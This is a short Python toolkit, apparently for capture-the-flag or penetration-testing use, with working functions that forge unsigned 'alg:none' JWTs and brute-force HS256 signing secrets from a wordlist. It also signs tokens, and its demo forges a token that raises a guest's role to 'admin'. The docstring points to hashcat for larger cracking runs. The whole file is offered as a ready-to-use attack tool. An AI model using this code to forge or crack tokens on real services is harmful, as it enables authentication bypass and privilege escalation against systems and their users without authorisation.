#!/usr/bin/env python3
"""
jwt_mac_toolkit.py -- JWT & MAC helpers.
 - jwt_decode(token)             : print header+payload
 - jwt_none(payload_dict)        : forge an alg:none token
 - jwt_hs256_crack(token, wl)    : brute HS256 secret over a wordlist
 - hmac_sha256(key,msg)
pip install (nothing required; stdlib). For cracking big: hashcat -m 16500.
"""
import base64, json, hmac, hashlib
def b64u_dec(s): return base64.urlsafe_b64decode(s+"="*(-len(s)%4))
def b64u_enc(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

def jwt_decode(token):
    h,p,sig=token.split(".")
    H=json.loads(b64u_dec(h)); P=json.loads(b64u_dec(p))
    print("header :",H); print("payload:",P); return H,P

def jwt_none(payload):
    h=b64u_enc(b'{"alg":"none","typ":"JWT"}')
    p=b64u_enc(json.dumps(payload,separators=(",",":")).encode())
    return (h+b"."+p+b".").decode()

def jwt_hs256_crack(token, wordlist_path):
    h,p,sig=token.split(".")
    signing=f"{h}.{p}".encode(); want=b64u_dec(sig)
    for line in open(wordlist_path,"rb"):
        k=line.strip()
        if hmac.new(k,signing,hashlib.sha256).digest()==want: return k
    return None

def jwt_sign_hs256(payload, secret, header=None):
    header=header or {"alg":"HS256","typ":"JWT"}
    h=b64u_enc(json.dumps(header,separators=(",",":")).encode())
    p=b64u_enc(json.dumps(payload,separators=(",",":")).encode())
    sig=b64u_enc(hmac.new(secret,h+b"."+p,hashlib.sha256).digest())
    return (h+b"."+p+b"."+sig).decode()

if __name__=="__main__":
    t=jwt_sign_hs256({"user":"guest","role":"user"}, b"secret")
    print("demo token:",t)
    jwt_decode(t)
    print("forged alg:none:", jwt_none({"user":"guest","role":"admin"}))
